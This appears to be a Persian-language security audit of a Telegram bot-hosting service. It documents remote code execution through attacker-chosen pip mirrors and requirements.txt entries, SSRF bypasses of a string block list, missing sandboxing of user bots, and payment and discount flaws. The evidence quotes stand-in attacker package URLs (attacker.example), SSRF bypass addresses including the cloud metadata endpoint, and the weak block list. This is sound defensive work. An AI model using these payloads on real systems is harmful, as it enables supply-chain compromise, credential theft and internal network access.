### C-06 — میرور سفارشی بدون اعتبارسنجی: نصب بسته از ایندکس دلخواه مهاجم روی مفسر اصلی کدبات (RCE/زنجیره‌ی تأمین و SSRF)، حتی بدون تأیید ادمین

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-04, G8-01
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/libraries.py` — route_callback شاخه custom_mirror (L54-L56) و route_state شاخه set_mirror (L124-L127)؛ مصرف در handlers/libraries.handle_install_lib_name (L85، L103-L115) و services/libraries._do_lib_install (L21-L25)
  - `kodbot/handlers/libraries.py` — handle_install_lib_name (L85, L101-L115) + services/libraries._do_lib_install (L21-L28) + routes/libraries.py route_callback custom_mirror (L54-L56) و route_state set_mirror (L124-L127)
- **فایلهای مرتبط دیگر:** `kodbot/config/constants.py`, `kodbot/handlers/libraries.py`, `kodbot/services/libraries.py`
- **توضیح مشکل:** متن دلخواه کاربر بدون هیچ بررسی (scheme، host، allowlist) به‌عنوان mirror در state ذخیره و سپس به cmd = [sys.executable, '-m', 'pip', 'install', lib_name, ..., '-i', mirror] داده می‌شود. اگر نام کتابخانه در approved_libraries فعال باشد، نصب بلافاصله و بدون بررسی ادمین اجرا می‌شود (handle_install_lib_name L103-L115). sys.executable مفسر خود کدبات است، پس setup.py/build backend بسته‌ی مهاجم با دسترسی کامل فرایند اصلی اجرا می‌شود (BOT_TOKEN، دیتابیس، کد همه‌ی کاربران). علاوه بر آن، pip درخواست HTTP به هر آدرس داخلی/خارجی می‌زند (SSRF). محدودیت پلن personal_mirror هم فقط در نمایش دکمه اعمال می‌شود، نه در مسیر.
  - _جنبهی تکمیلی (G8-01):_ هر کاربری (حتی غیرفعال و پلن free که personal_mirror=False دارد) با callback دستی custom_mirror به state set_mirror می‌رود؛ هر متنی به‌عنوان mirror بدون هیچ اعتبارسنجی (scheme/host/allowlist/پلن) در state ذخیره می‌شود و سپس handle_install_lib_name آن را عیناً به _do_lib_install می‌دهد که به pip با '-i <mirror>' پاس می‌کند. اگر نام کتابخانه در approved_libraries باشد (مثل requests که یک‌بار تایید شده) نصب «خودکار» و بدون دخالت مدیر انجام می‌شود و حتی approved_by به نام ADMIN_IDS[0] ثبت می‌شود. pip از ایندکس مهاجم یک sdist با setup.py مخرب دریافت و اجرا می‌کند، آن هم در همان مفسر خود کدبات (sys.executable و --break-system-packages). علاوه بر این mirror می‌تواند آدرس داخلی (مثلاً http://169.254.169.254/ یا سرویس‌های داخلی Railway) باشد (SSRF) و ۳۰۰ کاراکتر آخر خروجی pip برای کاربر ارسال می‌شود. بررسی is_active_user فقط روی callback install_lib است و مسیرهای custom_mirror/select_mirror آن را دور می‌زنند.
- **شرایط وقوع:** کاربر callback custom_mirror (یا set_mirror) بفرستد، آدرس ایندکس خود (مثلاً http://attacker/simple) را ارسال کند و سپس نام یک کتابخانه‌ی از پیش تأییدشده (مثل requests) را بدهد. برای کتابخانه‌ی تأییدنشده هم کافی است ادمین درخواست را تأیید کند (میرور در پیام ادمین فقط به‌صورت متن نمایش داده می‌شود).
- **تأثیر احتمالی:** اجرای کد دلخواه روی سرور اصلی و تسخیر کامل سرویس (افشای توکن ربات و توکن پرداخت، دیتابیس، دسترسی به ربات‌های همه‌ی کاربران)، و SSRF به شبکه‌ی داخلی Railway.
- **دلیل قرار گرفتن در سطح ضروری:** تزریق ورودی کاربر به عملیات نصب/اجرای کد با دور زدن بازبینی ادمین؛ شدیدترین دسته‌ی آسیب‌پذیری.
- **راهکار اصلاح:** ریشه در دو نقطه: (۱) routes/libraries.py: state set_mirror فقط URL معتبر https با host در allowlist (IRAN_MIRRORS + میرورهای تأییدشده توسط ادمین) بپذیرد و custom_mirror/select_mirror/set_mirror فقط برای پلن دارای personal_mirror و کاربر فعال در دسترس باشد؛ (۲) services/libraries._do_lib_install / handlers/libraries.handle_install_lib_name: اگر mirror خارج از allowlist است نصب خودکار انجام نشود و درخواست برای ادمین با هشدار صریح ارسال شود؛ اعتبارسنجی مجدد mirror در _do_lib_install (دفاع در عمق). سازگاری: رکوردهای قدیمی library_installs.mirror_url تغییر نمی‌کنند.
- **شواهد:** libraries.py(routes) L124-L127: elif st == "set_mirror": mirror = text.strip(); set_state(user_id, "install_lib_name", {"mirror": mirror}). handlers/libraries.py L85: mirror = state["data"].get("mirror", None); L103-L115: if approved_lib: ... threading.Thread(target=lambda: _do_lib_install(lib_name, mirror, ...)).start(). services/libraries.py L21-L25: cmd = [sys.executable, "-m", "pip", "install", lib_name, "--cache-dir", ...]; if mirror: cmd.extend(["-i", mirror]). فهرست بدون shell است (تزریق shell ندارد) اما مقدار -i کاملاً در اختیار کاربر است.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-07 — دور زدن سقف max_uses کد تخفیف (حتی کد یک‌بارمصرف/۱۰۰٪) با اعتبارسنجی در لحظه‌ی ورود و مصرف بی‌شرط در لحظه‌ی پرداخت

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-05, G4_routes-11
- **فایل و محل دقیق:**
  - `kodbot/services/discounts.py` — validate_discount_code (L14-L47) + apply_discount_code (L50-L57)
  - `kodbot/handlers/routes/commerce.py` — route_state enter_discount_code (L60-L86)؛ مصرف در handlers/commerce/subscription.handle_pay_now و services/payments._activate_subscription (L43-L44) و services/discounts.apply_discount_code (L50-L57)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/commerce/subscription.py`, `kodbot/handlers/routes/commerce.py`, `kodbot/services/payments.py`
- **توضیح مشکل:** اعتبار کد (used_count < max_uses، is_active، انقضا) فقط هنگام ورود کد در state enter_discount_code بررسی می‌شود؛ مقدار تخفیف در state ذخیره و بعداً در pay_now استفاده می‌شود. apply_discount_code در لحظه‌ی پرداخت بدون هیچ شرطی used_count را افزایش می‌دهد. بنابراین هر تعداد کاربر که کد را قبل از اولین پرداخت وارد کنند تخفیف می‌گیرند؛ کدی که بعد از ورود غیرفعال/منقضی شود نیز همچنان قابل استفاده است. در مسیر تخفیف ۱۰۰٪ اشتراک رایگان بی‌واسطه فعال می‌شود.
  - _جنبهی تکمیلی (G4_routes-11):_ validate_discount_code فقط در این state اجرا و نتیجه (amount_off، discount_code_id) در state ذخیره می‌شود. pay_now و _activate_subscription بدون اعتبارسنجی مجدد تخفیف را اعمال می‌کنند و apply_discount_code بدون شرط used_count < max_uses شمارنده را افزایش می‌دهد. پس چند کاربر می‌توانند هم‌زمان یک کد max_uses=1 (مثل کد points_redemption) را رزرو و همه با تخفیف پرداخت کنند؛ کد منقضی‌شده هم اگر قبلاً وارد شده باشد پذیرفته می‌شود؛ یک کاربر هم می‌تواند پیش از اولین پرداخت چند فاکتور با یک کد بسازد.
- **شرایط وقوع:** صاحب یک کد یک‌بارمصرف (مثلاً کد برنده‌ی هفته یا تبدیل امتیاز) آن را به چند حساب دیگر بدهد و همه پیش از پرداخت اول کد را وارد کنند.
- **تأثیر احتمالی:** از دست رفتن درآمد؛ با کد ۱۰۰٪ اشتراک رایگان نامحدود؛ used_count بیش از max_uses (ناسازگاری داده).
- **دلیل قرار گرفتن در سطح ضروری:** دور زدن کنترل یکپارچگی پرداخت (limit bypass) که به‌سادگی و بدون ابزار خاص قابل بهره‌برداری است.
- **راهکار اصلاح:** مصرف/رزرو اتمیک: در pay_now (پیش از صدور فاکتور یا فعال‌سازی رایگان) و دوباره در pre_checkout، کد با 'UPDATE discount_codes SET used_count=used_count+1 WHERE id=? AND is_active=1 AND used_count<max_uses AND (expires_at IS NULL OR expires_at>?)' و بررسی rowcount==1 همراه INSERT در discount_uses در یک تراکنش مصرف شود؛ در صورت عدم موفقیت، پرداخت با پیام مناسب رد شود (answerPreCheckoutQuery ok=False). handle_pre_checkout (بخش commerce) payload را اعتبارسنجی کند.
- **شواهد:** Harness: کد max_uses=1 → validate_discount_code برای 222 و 333 هر دو True؛ پس از دو _activate_subscription: discount_codes used_count=2, max_uses=1. routes/commerce.py L64-L77: فقط validate_discount_code و set_state؛ subscription.handle_pre_checkout همیشه ok=True.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-08 — اجرای کد ربات کاربر بدون هیچ ایزوله‌سازی؛ دسترسی کامل به دیتابیس اصلی، اسرار و ربات‌های دیگر

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-01
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — start_bot_process (L111-L160)
- **فایلهای مرتبط دیگر:** `kodbot/config/paths.py`, `kodbot/handlers/hosting/bots.py`, `kodbot/services/hosting/backups.py`, `kodbot/services/hosting/env_vars.py`, `kodbot/services/hosting/staging.py`, `kodbot/services/hosting/updates.py`
- **توضیح مشکل:** پروسه‌ی ربات کاربر با Popen و با همان کاربر سیستم‌عامل (به‌احتمال زیاد root در کانتینر Railway، چون Dockerfile/USER وجود ندارد) و بدون chroot/namespace اجرا می‌شود. build_bot_env فقط متغیرهای محیطی خود پروسه‌ی فرزند را پاک می‌کند، ولی کد کاربر می‌تواند مستقیماً DATA_DIR/kodbot.db را باز کند (cwd ربات DATA_DIR/deployed_bots/<x> است، پس ../../kodbot.db) و از آن payment_token (جدول settings)، مقادیر متن‌ساده‌ی bot_env_vars همه‌ی ربات‌ها، اطلاعات کاربران و پرداخت‌ها را بخواند؛ همچنین /proc/<pid کدبات>/environ را (هم‌uid) بخواند و BOT_TOKEN و PAYMENT_TOKEN را بدزدد، کد و دیتابیس ربات‌های دیگر را بخواند/تغییر دهد، و حتی پروسه‌ی کدبات را kill کند. RLIMIT_NPROC هم برای root اعمال نمی‌شود. کامنت L114-L126 خودش این را تأیید می‌کند.
- **شرایط وقوع:** هر ربات تأییدشده (یا آپدیت تأییدشده) که کد مخرب دارد یا در زمان اجرا کد از اینترنت دانلود و exec می‌کند؛ بازبینی ادمین تنها مانع است و با کد obfuscate یا بارگیری پویا دور زده می‌شود.
- **تأثیر احتمالی:** افشای توکن ربات اصلی (تصاحب کامل کدبات)، توکن پرداخت، داده‌ی همه‌ی کاربران و اسرار ربات‌های دیگر؛ امکان تخریب داده و از کار انداختن سرویس.
- **دلیل قرار گرفتن در سطح ضروری:** افشای داده‌ی حساس و دسترسی غیرمجاز بین‌کاربری با کد کاربر که عملاً قابل بهره‌برداری است = ضروری.
- **راهکار اصلاح:** اجرای هر ربات با uid/gid اختصاصی و بدون امتیاز: Popen(user=..., group=..., extra_groups=[], umask=0o077) (پایتون 3.9+؛ کدبات در کانتینر root است)؛ chown پوشه‌ی هر ربات به uid خودش؛ مالکیت DATA_DIR و kodbot.db و backups و bot_logs و pending dirs با کاربر کدبات و مجوز 0700/0600؛ با uid متفاوت، /proc/<pid>/environ کدبات غیرقابل‌خواندن می‌شود و RLIMIT_NPROC معنا پیدا می‌کند. کدبات باید پس از آن لاگ و فایل‌های ربات را با حذر از symlink بخواند (G1-H03). ایزوله‌سازی شبکه در سطح زیرساخت مستند شود.
- **شواهد:** process.py L152-L160: subprocess.Popen([sys.executable, file_path], cwd=str(Path(file_path).parent), env=build_bot_env(bot_id), preexec_fn=...) بدون user/group. کامنت L115-L124: «کد کاربر همچنان با همان کاربر سیستم‌عامل و همان دسترسی فایل/شبکه سرور اصلی اجرا می‌شود». هارنس: paths.BOTS_DIR=<DATA_DIR>/deployed_bots و DB=<DATA_DIR>/kodbot.db. schema: bot_env_vars(value TEXT) متن ساده؛ routes/admin.py L450: set_setting('payment_token', ...) در همان kodbot.db. env_vars.build_bot_env فقط os.environ فرزند را فیلتر می‌کند.
- **وضعیت اصلاح:** 🟡 رفع جزئی (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-09 — اجرای مشخصه‌های دلخواه pip از requirements.txt با محیط کامل اسرار کدبات و بدون محدودیت منابع

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G2-01
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/requirements.py` — collect_bot_requirements (L60-L86، به‌ویژه L71-L74)، _pip_install_cmd (L89-L92)، install_bot_requirements_sync (L120-L121)، auto_install_bot_requirements (L196-L200)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/libraries.py`, `kodbot/services/hosting/lifecycle.py`, `kodbot/services/libraries.py`
- **توضیح مشکل:** هر خط requirements.txt که با '#' یا '-' شروع نشود فقط با re.split روی [>=<!;\[] بریده می‌شود و باقی‌مانده بدون هیچ اعتبارسنجی نام (PEP 508) به‌عنوان یک آرگومان به `pip install` داده می‌شود. پس مشخصه‌هایی مثل `x @ https://attacker/x.tar.gz`، `git+https://...`، `./localpkg` یا مسیر مطلق دست‌نخورده نصب می‌شوند. pip با subprocess.run بدون پارامتر env اجرا می‌شود و کل os.environ پروسه‌ی اصلی (BOT_TOKEN، PAYMENT_TOKEN، ADMIN_IDS، RAILWAY_*) را به ارث می‌برد و هیچ RLIMIT یا setsid ندارد؛ در حالی که خود پروسه‌ی ربات کاربر عمداً با build_bot_env بدون اسرار و با RLIMIT اجرا می‌شود. نصب sdist (حتی برای یک نام ساده‌ی PyPI که مهاجم منتشر کرده یا با import در کد آمده) setup.py/بک‌اند build را با همین محیط اجرا می‌کند و در site-packages مشترک میزبان (--break-system-packages) می‌نویسد.
- **شرایط وقوع:** کاربر پروژه‌ای با requirements.txt حاوی URL/VCS/مسیر یا import یک پکیج مخرب منتشرشده ارسال کند؛ نصب هنگام تأیید استقرار (auto_install)، تأیید آپدیت، یا «استقرار دوباره» که خود کاربر بدون تأیید ادمین می‌زند (lifecycle.redeploy_bot_service L135) اجرا می‌شود. ربات در حال اجرا هم می‌تواند requirements.txt پوشه‌ی خودش را بازنویسی کند و سپس کاربر redeploy بزند.
- **تأثیر احتمالی:** اجرای کد دلخواه خارج از محدودیت‌های پروسه‌ی ربات، افشای توکن ربات اصلی و توکن پرداخت (کنترل کامل ربات کدبات و جعل پرداخت)، جایگزینی پکیج‌های خود میزبان (مثلاً `requests @ <wheel مخرب>`) و درِ پشتی پایدار در پروسه‌ی اصلی پس از ری‌استارت؛ دور زدن مکانیزم امنیتی صریح build_bot_env.
- **دلیل قرار گرفتن در سطح ضروری:** آسیب‌پذیری قابل‌بهره‌برداری از راه دور با ورودی کاملاً تحت کنترل کاربر که به افشای اسرار حساس و اجرای کد در زمینه‌ی میزبان می‌رسد؛ طبق تعریف بخش ۴ ضروری است. (حتی با نبود ایزوله‌سازی کامل، این مسیر دفاع موجود — حذف اسرار و RLIMIT — را کاملاً دور می‌زند.)
- **راهکار اصلاح:** ۱) یک تابع مشترک parse/validate برای مشخصه‌ها: فقط نام PEP 508 (`^[A-Za-z0-9]([A-Za-z0-9._-]*[A-Za-z0-9])?$`) به‌همراه extras و specifier نسخه‌ی معتبر پذیرفته شود؛ هر خط حاوی '@'، '://'، 'git+'، '/'، '\\'، '.' در ابتدا یا فاصله‌ی غیرمجاز رد و گزارش شود. ۲) pip با env ساخته‌شده از os.environ منهای اسرار (بازاستفاده از _is_kodbot_secret_env در env_vars.py) و `--no-input` اجرا شود؛ در صورت امکان همان RLIMITهای پروسه‌ی ربات (preexec_fn) هم اعمال شود. ۳) _pip_install_cmd تنها سازنده‌ی فرمان باشد و auto_install هم از آن استفاده کند. ۴) همین env امن برای services/libraries.py (_do_lib_install) و pip uninstall در handlers/admin/libraries.py هم اعمال شود.
- **شواهد:** کد: L72 `lib_name = re.split(r"[>=<!;\[]", lib)[0].strip()` و L121 `subprocess.run(_pip_install_cmd(lib), capture_output=True, text=True, timeout=...)` بدون env؛ مقایسه با process.py L158 `env=build_bot_env(bot_id)` و preexec_fn=_apply_resource_limits. اجرای پویا با harness روی DATA_DIR موقت: requirements.txt شامل `evilpkg @ https://attacker.example/evil-1.0.tar.gz`، `git+https://attacker.example/repo.git`، `./localpkg` → collect_bot_requirements خروجی ['evilpkg @ https://attacker.example/evil-1.0.tar.gz', 'git+https://attacker.example/repo.git', './localpkg', ...] داد؛ install_bot_requirements_sync فراخوانی fake subprocess.run را با argv ['/usr/bin/python3','-m','pip','install','evilpkg @ https://attacker.example/evil-1.0.tar.gz', ...] و بدون کلید env ثبت کرد و ردیف library_installs با همین رشته به وضعیت installed ساخته شد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-10 — SSRF در ابزار استخراج سایت: بلاک‌لیست رشته‌ای قابل دور زدن، دنبال کردن redirect و واکشی assetهای دلخواه

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-01
- **فایل و محل دقیق:**
  - `kodbot/services/web_scrape.py` — _extract_site_zip (L55-L121: session.get L70، fetch_asset L80-L91، حلقه‌های asset L93-L104)؛ handle_web_scrape_url_input در handlers/web/tools.py (L100-L142، بلاک‌لیست L116-L121)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/web/tools.py`
- **توضیح مشکل:** تنها محافظت در برابر دسترسی به شبکه‌ی داخلی یک مقایسه‌ی رشته‌ای روی netloc آدرس اولیه است (startswith روی 'localhost','127.','10.','192.168.','169.254.','::1','0.0.0.0'). این بررسی: (۱) IPv6 براکت‌دار ([::1]، [::ffff:127.0.0.1])، IP دهدهی (2130706433)، '0'، userinfo (user@127.0.0.1)، بازه‌ی 172.16/12 و نام‌های داخلی Railway (*.railway.internal) و هر نام DNS که به IP خصوصی resolve شود را رد نمی‌کند؛ (۲) requests به‌طور پیش‌فرض redirect را دنبال می‌کند، پس سایت بیرونی می‌تواند به آدرس داخلی redirect کند؛ (۳) همه‌ی src/href داخل HTML سایت مهاجم (link/script/img) بدون هیچ بررسی‌ای با urljoin واکشی و محتوایشان داخل ZIP به کاربر برگردانده می‌شود. برای دامنه‌های verified تحویل خودکار و بدون بازبینی ادمین است و حتی برای دامنه‌ی جدید، درخواست سمت سرور قبل از بازبینی اجرا می‌شود.
- **شرایط وقوع:** هر کاربر (حتی پلن رایگان) از منوی «ابزارهای وب ▸ استخراج صفحه» یک URL مانند http://[::1]:PORT/ یا http://2130706433/ یا آدرس سایت خود که در HTML آن <img src="http://169.254.169.254/..."> یا <link href="http://service.railway.internal/..."> قرار داده، می‌فرستد.
- **تأثیر احتمالی:** دسترسی خواندنی کامل (full-read SSRF) به سرویس‌های localhost کانتینر (از جمله سرویس‌های HTTP ربات‌های کاربران دیگر که در همان کانتینر اجرا می‌شوند و media server)، شبکه‌ی خصوصی Railway (دیتابیس‌ها/سرویس‌های داخلی) و آدرس‌های link-local؛ محتوای پاسخ در ZIP به مهاجم تحویل داده می‌شود. اسکن پورت/شبکه‌ی داخلی نیز ممکن است.
- **دلیل قرار گرفتن در سطح ضروری:** آسیب‌پذیری واقعاً قابل‌بهره‌برداری توسط کاربر غیرمدیر با افشای داده‌ی داخلی؛ طبق تعریف، بحرانی.
- **راهکار اصلاح:** یک تابع مشترک اعتبارسنجی مقصد در services/web_scrape.py: scheme فقط http/https، رد userinfo، resolve نام با socket.getaddrinfo و رد هر IP که ipaddress آن is_private/is_loopback/is_link_local/is_reserved/is_multicast/is_unspecified باشد (شامل IPv4-mapped IPv6) و نام‌های *.internal/*.local؛ اتصال به همان IP resolve‌شده (جلوگیری از DNS rebinding، مثلاً با adapter یا بررسی peer IP پس از اتصال)؛ allow_redirects=False و دنبال کردن دستی redirect با اعتبارسنجی هر hop و سقف تعداد؛ اعمال همان اعتبارسنجی روی هر asset قبل از fetch. حذف بلاک‌لیست رشته‌ای فعلی در tools.py و فراخوانی تابع مشترک.
- **شواهد:** آزمایش با harness (DATA_DIR موقت، _extract_site_zip با mock جایگزین شد): از 11 آدرس، این 7 مورد از بلاک‌لیست عبور کردند و به extractor رسیدند: http://[::1]:8080/ ، http://2130706433/ ، http://0/ ، http://user@127.0.0.1/ ، http://172.17.0.1/ ، http://postgres.railway.internal:5432/ ، http://[::ffff:127.0.0.1]/. آزمایش دوم: requests.Session با fake جایگزین شد و صفحه‌ای با 500 تگ img و یک img به http://169.254.169.254/latest/meta-data/ برگرداند → 502 درخواست GET ارسال شد، آدرس 169.254 واکشی شد، kwargs درخواست اول {} (بدون allow_redirects=False). کد: `blocked = ("localhost", "127.", ...)\nif domain.startswith(blocked) or any(f".{b}" in domain for b in blocked)` و `r = session.get(full_url, timeout=10)`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-11 — اجرای تست‌ها با دستور مستند README، دیتابیس واقعی DATA_DIR را تغییر می‌دهد و شناسه‌ی 444 را مدیر دائمی می‌کند؛ تست ایزوله‌بودن در discover شکست می‌خورد

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-06
- **فایل و محل دقیق:**
  - `tests/test_services.py` — tests/test_services.py L19-L21 (os.environ.setdefault) + tests/test_smoke.py L20-L23, L113-L114, L188-L194 + README.md L40
- **فایلهای مرتبط دیگر:** `README.md`, `tests/test_smoke.py`
- **توضیح مشکل:** در unittest discover ابتدا test_services import می‌شود که با setdefault، DATA_DIR موجود در محیط (مثلاً /app/data روی Railway) را نگه می‌دارد و با import staging، ماژول kodbot.config.paths را با همان مسیر ثابت می‌کند. سپس test_smoke، os.environ['DATA_DIR'] را به پوشه‌ی موقت تغییر می‌دهد ولی paths قبلاً بارگذاری شده است؛ پس init_db، process_update، مسدود/آزادکردن کاربر و test_add_manager_updates_admin_ids_everywhere روی دیتابیس واقعی اجرا می‌شوند و extra_admin_ids=[444] در admin_settings ذخیره می‌شود. بدون DATA_DIR محیطی هم test_data_dir_is_isolated شکست می‌خورد.
- **شرایط وقوع:** اجرای 'python -m unittest discover -s tests -v' (دستور README) در محیطی که DATA_DIR تنظیم است (کانتینر Railway).
- **تأثیر احتمالی:** اعطای دسترسی مدیر به کاربر ناشناس 444 در دیتابیس تولید، درج کاربران آزمایشی و تغییر تنظیمات (کانال، REQUIRED_INVITES) در داده‌ی واقعی؛ ادعای README نادرست است.
- **دلیل قرار گرفتن در سطح ضروری:** منجر به دسترسی غیرمجاز مدیر و آلودگی داده‌ی تولید می‌شود؛ شرط وقوع صرفاً اجرای دستور مستندشده است.
- **راهکار اصلاح:** یک ماژول راه‌انداز مشترک (مثلاً tests/_bootstrap.py) که همه‌ی فایل‌های تست اول import کنند و DATA_DIR را همیشه (نه setdefault) روی یک tempdir تازه بگذارد و پیش از هر import از kodbot اجرا شود؛ در test_smoke.setUpClass پیش از init_db با assert بررسی شود که paths.DB_PATH زیر tempdir است وگرنه کل تست‌ها skip/abort شوند. README پس از اصلاح به‌روز شود.
- **شواهد:** Harness با DATA_DIR=/tmp/FAKE_PROD_VOLUME_* و ترتیب discover (architecture, services, smoke): 30 تست، 1 شکست (test_data_dir_is_isolated: False is not true)؛ پوشه‌ی FAKE_PROD شامل kodbot.db با users [(111,0),(222,0),(333,0)] و admin_settings ('extra_admin_ids','[444]').
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-12 — چرخه‌ی فاکتور بدون رکورد سمت سرور: pre_checkout همه را تأیید می‌کند، pay_now فاکتورهای متعدد با یک کد تخفیف می‌سازد و پرداخت دوم بدون فعال‌سازی و بدون ثبت از دست می‌رود

- **دسته:** دیتابیس | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-05
- **فایل و محل دقیق:**
  - `kodbot/handlers/commerce/subscription.py` — handle_pay_now (L111-L172، payload L145-L146، send_invoice L166-L172)؛ handle_pre_checkout (L175-L180)؛ handle_successful_payment (L183-L206)
- **فایلهای مرتبط دیگر:** `kodbot/db/schema.py`, `kodbot/handlers/routes/commerce.py`, `kodbot/services/discounts.py`, `kodbot/services/payments.py`
- **توضیح مشکل:** (۱) handle_pre_checkout بدون هیچ بررسی‌ای ok=True برمی‌گرداند؛ payload، مبلغ، معتبر بودن پلن/مدت، معتبر بودن/مصرف نشدن کد تخفیف و مطابقت پرداخت‌کننده با user_id داخل payload بررسی نمی‌شود. (۲) handle_pay_now بعد از send_invoice وضعیت awaiting_payment را پاک/قفل نمی‌کند و هیچ رکورد pending با شناسه‌ی یکتا نمی‌سازد؛ هر کلیک یک فاکتور جدید با همان مبلغ تخفیف‌خورده و payload (در یک ثانیه) کاملاً یکسان صادر می‌کند. (۳) handle_successful_payment مبلغ پرداختی را با قیمت مورد انتظار مقایسه نمی‌کند و payload ناشناخته را بی‌صدا نادیده می‌گیرد (نه لاگ، نه اطلاع به ادمین). نتیجه: با یک کد تخفیف یک‌بارمصرف چند فاکتور تخفیف‌دار قابل پرداخت است؛ پرداخت دوم در _activate_subscription → apply_discount_code با IntegrityError (UNIQUE discount_uses) کرش می‌کند، پیش از UPDATE users و INSERT payments؛ پول کسر شده ولی اشتراک فعال نمی‌شود و هیچ ردی از تراکنش در DB نمی‌ماند. همچنین فاکتور قدیمی بعد از تغییر قیمت (services.pricing) با قیمت قدیم قابل پرداخت است.
- **شرایط وقوع:** کاربر روی «پرداخت» چند بار کلیک می‌کند (یا پیام فاکتور را دوباره/فوروارد شده پرداخت می‌کند) و بیش از یک فاکتور تخفیف‌دار را می‌پردازد؛ یا ادمین قیمت را تغییر می‌دهد و کاربر فاکتور قدیمی را می‌پردازد.
- **تأثیر احتمالی:** از دست رفتن پول پرداختی کاربر بدون فعال‌سازی و بدون رکورد قابل پیگیری (از دست رفتن داده‌ی مالی)، دور زدن قیمت جدید، استفاده‌ی مکرر از تخفیف تا قبل از برخورد به constraint، و نبود هیچ ابزار تطبیق/ممیزی.
- **دلیل قرار گرفتن در سطح ضروری:** یکپارچگی پرداخت و از دست رفتن داده‌ی تراکنش‌های واقعی؛ بحرانی. (ریشه‌ی IntegrityError و عدم idempotency در payments/discounts قبلاً توسط بخش دیگر گزارش شده؛ اینجا نقص مسیر handler و نبود اعتبارسنجی pre_checkout گزارش می‌شود.)
- **راهکار اصلاح:** جدول invoices/pending_payments (در schema) با nonce یکتا در payload، user_id، plan، duration، amount مورد انتظار، discount_code_id، وضعیت (pending/paid/cancelled) و expires_at. handle_pay_now: در یک تراکنش فاکتور قبلی pending همان کاربر را cancel کند، رکورد جدید بسازد، state را پاک کند. handle_pre_checkout: رکورد را با nonce پیدا کند و فقط وقتی pending، منقضی‌نشده، total_amount==amount*10، currency درست، from.id==user_id و کد تخفیف هنوز قابل مصرف است ok=True بدهد، وگرنه ok=False با error_message. handle_successful_payment: رکورد را atomically از pending به paid تغییر دهد (UPDATE ... WHERE status='pending' و بررسی rowcount، UNIQUE روی telegram_payment_charge_id) و فقط سپس _activate_subscription (که خود باید در یک تراکنش واحد کد تخفیف را مصرف کند) را صدا بزند؛ payload ناشناخته/عدم تطابق مبلغ را لاگ و به ادمین اطلاع دهد.
- **شواهد:** harness (DATA_DIR موقت): کاربر basic، کد 50٪ با max_uses=1، checkout:professional:monthly → enter_discount → وارد کردن کد → سه بار pay_now: 3 فراخوانی sendInvoice با amount=1000000 و payload یکسان 'sub_professional_monthly_600_1795690326_1'؛ state همچنان awaiting_payment. سپس شبیه‌سازی successful_payment برای هر سه: اولی فعال شد، دومی `sqlite3.IntegrityError: UNIQUE constraint failed: discount_uses.code_id, discount_uses.user_id` در payments.py L44 → جدول payments فقط 1 ردیف داشت. handle_pre_checkout برای payload دلخواه با total_amount=10 → {'pre_checkout_query_id': 'q1', 'ok': True}. handle_successful_payment با payload 'sub_professional_yearly_999_0_0' و total_amount=10 → ردیف payments (600,'professional','yearly',1) و 6000 امتیاز هدیه. payload 'other_x' → هیچ فراخوانی API و هیچ لاگی.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### C-13 — پرداخت موفق با کد تخفیفِ قبلاً مصرف‌شده توسط همان کاربر، به‌خاطر IntegrityError اشتراک را فعال نمی‌کند و پرداخت ثبت نمی‌شود

- **دسته:** دیتابیس | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-04
- **فایل و محل دقیق:**
  - `kodbot/services/payments.py` — _activate_subscription (L43-L44) + services/discounts.apply_discount_code (L50-L57)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/commerce/subscription.py`, `kodbot/services/discounts.py`
- **توضیح مشکل:** apply_discount_code قبل از هر کاری و در تراکنش جدا اجرا می‌شود و INSERT در discount_uses (UNIQUE(code_id,user_id)) برای بار دوم IntegrityError می‌دهد؛ استثنا از _activate_subscription بیرون می‌رود و UPDATE users و INSERT payments هرگز اجرا نمی‌شوند (process_update فقط لاگ می‌کند). در handle_pay_now پس از send_invoice، state پاک نمی‌شود، پس کاربر می‌تواند چند فاکتور با همان discount_code_id بسازد و پرداخت کند.
- **شرایط وقوع:** کاربر کد تخفیف را وارد کند، دو بار «پرداخت» بزند (دو فاکتور) و هر دو را بپردازد؛ یا دو پرداخت همزمان.
- **تأثیر احتمالی:** پول کاربر از درگاه کسر شده ولی هیچ اشتراک یا رکورد پرداختی ثبت نمی‌شود (از دست رفتن داده‌ی مالی، نیاز به رسیدگی دستی بدون سابقه).
- **دلیل قرار گرفتن در سطح ضروری:** از دست رفتن پرداخت واقعی و داده‌ی مالی = data loss در مسیر پرداخت.
